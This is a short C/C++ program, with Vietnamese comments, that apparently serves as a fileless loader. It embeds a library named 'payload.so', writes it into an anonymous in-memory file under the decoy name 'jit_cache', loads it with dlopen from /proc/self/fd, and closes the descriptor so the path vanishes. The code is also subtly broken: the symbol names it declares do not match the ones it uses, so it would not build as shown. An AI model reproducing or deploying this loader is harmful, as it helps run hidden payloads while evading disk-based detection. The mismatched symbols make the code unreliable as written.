#include <sys/syscall.h>
#include <sys/mman.h>
#include <dlfcn.h>
#include <unistd.h>
#include <stdio.h>
#include <string.h>

// Tương đương include_bytes! của Rust
// Nhúng payload.so vào binary lúc compile
extern "C" {
    extern const char _binary_libpayload_so_start[];
extern const char _binary_libpayload_so_end[];
extern const size_t _binary_libpayload_so_size;
}

int main() {
    // 1. Tính size payload
    size_t size = _binary_payload_so_end - _binary_payload_so_start;

    // 2. memfd_create (syscall 319 trên x86_64, 279 trên arm64)
    int fd = syscall(SYS_memfd_create, "jit_cache", MFD_CLOEXEC);
    if (fd < 0) { perror("memfd_create"); return 1; }

    // 3. Ghi payload vào fd
    write(fd, _binary_payload_so_start, size);

    // 4. dlopen từ /proc/self/fd/<n>
    char path[64];
    snprintf(path, sizeof(path), "/proc/self/fd/%d", fd);
    void* handle = dlopen(path, RTLD_NOW);
    if (!handle) {
        fprintf(stderr, "dlopen failed: %s\n", dlerror());
        return 1;
    }

    printf("[+] Library loaded from RAM successfully!\n");
    // close fd — mapping vẫn còn, nhưng tên /proc/self/fd/N biến mất
    close(fd);
    return 0;
}